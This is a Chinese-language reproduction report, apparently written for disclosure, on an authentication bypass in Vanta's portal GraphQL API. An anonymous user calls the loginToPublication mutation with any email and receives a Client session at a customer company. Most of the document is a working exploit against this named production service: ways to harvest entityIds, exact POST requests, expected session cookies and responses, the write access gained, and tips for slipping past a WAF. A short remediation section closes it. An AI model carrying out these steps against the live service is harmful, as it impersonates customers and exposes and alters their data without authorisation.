# Vanta portal.vanta.com GraphQL loginToPublication 未验证邮箱所有权即下发 Client 会话

## 一句话
`loginToPublication` 只认「已发布 publication 的 entityId + 任意邮箱字符串」，**当场创建并下发 Client 用户会话**，无邮件确认、无 magic-link、无邀请关系校验。
影响：匿名者可用任意邮箱成为某客户公司下的 Client（在该 project 上是 Collaborator，`canEditCollabSections=true`）。

## 前置条件（缺一不可）
1. `https://portal.vanta.com/api/graphql` 可达，POST + `Content-Type: application/json`。
2. 一个**已发布** publication 的 `entityId`（注意：未发布/草稿的 entityId 不会建 Client 会话）。
   - 取法：找一个公开分享页 `https://portal.vanta.com/<groupEntityId>/<pageEntityId>`，
     页面预置数据里含 publication entityId；或用匿名可读的 `ClientViewProjectGroupOrPublication`
     查询读 `publication.entityId`（该查询本身匿名即可读，属于同一条链的入口面）。
3. 无需任何账号 / Cookie / Token。

## 复现请求

### Step 1 —— 触发（干净 cookie jar，重点看响应头）
```
POST /api/graphql HTTP/1.1
Host: portal.vanta.com
Content-Type: application/json

{"query":"mutation{loginToPublication(email:\"attacker@example.com\",entityId:\"<PUBLICATION_ENTITY_ID>\"){__typename}}"}
```
预期：`HTTP/1.1 200`，响应头
```
Set-Cookie: -session=s%3A<REDACTED>.xlDQ...; Path=/; HttpOnly; Secure; SameSite=Lax
```
（express-session 的 signed cookie，值是 `s:<sid>.<hmac>` 的 urlencode 形式）

### Step 2 —— 验活（带上 Step 1 的 cookie）
```
POST /api/graphql HTTP/1.1
Host: portal.vanta.com
Content-Type: application/json
Cookie: -session=<REDACTED>

{"query":"{me{entityId email isClient company{entityId name}}}"}
```
预期：
```json
{"data":{"me":{"entityId":"22USpSb7WboK","email":"attacker@example.com",
  "isClient":true,"company":{"entityId":"uo6J6COaAItB","name":"<CLIENT_COMPANY>"}}}}
```
`email` 原样等于你填的任意字符串对应的账户邮箱，`isClient=true`，公司是目标 publication 的所属客户。

### Step 3 —— 负控（判定成立的关键）
| 对照 | 预期 |
|---|---|
| 内部 staff 域名邮箱（如 `templates@<内部域>`）调同一 mutation | 200 但**无** Set-Cookie（走 staff 流程，不建 Client 会话） |
| 随机/伪造 entityId | 200 但**无** Set-Cookie |
| 同一邮箱重复调 | 每次均可新签发（无一次性/无 IP 绑定） |

## 判据
- 成功 = 响应头有 `Set-Cookie: -session=` **且** `me` 返回 `isClient=true` + 非空 `company`。
- 只看到 200 / `{"data":{"loginToPublication":{"__typename":"..."}}}` 但无 Set-Cookie → 未命中（多半 entityId 不是已发布 publication，或邮箱落在 staff 域）。

## 拿到会话之后（权限边界）
- 读：该 publication / project 的客户可见内容。
- 写：该类 Client 在对应 project 上 `canEditCollabSections=true`，可写协作区（标题/正文/附件元数据一类）。
- 验证写入请用无害值并立刻回滚，别直接改生产内容。

## 失败时的常见原因
1. **entityId 不是"已发布"的 publication** —— 最常见。分享页必须真实可匿名打开。
2. 邮箱用了目标公司内部 staff 域名 → 服务端识别为员工，走另一条不建 Client 的路径。
3. 复用了浏览器里已有的 `-session` cookie（已登录 staff/Client 会话）→ 看起来"有 cookie"其实不是新签发的。必须空 jar 起测，只看响应头。
4. GraphQL 报参数校验错 → 字段名大小写/必填参数（`email` + `entityId`）拼错。
5. 被 WAF/风控挡住 → 单发、慢速、真实 UA；本漏洞不需要批量，逐邮箱一次即可。

## 修复视角（供防守参考）
mutation 应在下发会话前校验：该 email 与 publication 是否存在既有邀请/成员关系，或强制走邮箱确认（token 一次性、绑定 entityId 与邮箱）。
